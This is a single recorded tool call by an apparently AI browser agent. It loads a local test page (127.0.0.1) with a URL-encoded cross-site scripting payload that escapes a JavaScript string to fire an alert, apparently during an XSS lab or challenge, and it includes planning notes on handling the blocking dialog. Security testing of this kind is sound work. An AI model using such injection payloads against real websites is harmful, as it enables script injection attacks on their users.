# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s，tab_new导航超时(弹窗阻塞)后转tab_switch回原tab再eval；仍阻塞则按否定结论收口","directly_call_identifier":"tab_new_payload_dialog_probe","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"tab_new","session":"ai-browser","timeout":8,"url":"http://127.0.0.1:32881/page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F"},"next_movements":[{"content":"tab_new新标签打开payload URL取证：alert阻塞新tab后切回原tab抓状态，确认对话框内容不可直接读取时按否定结论收口","id":"dialog_hijack_probe","op":"doing"}]}
```

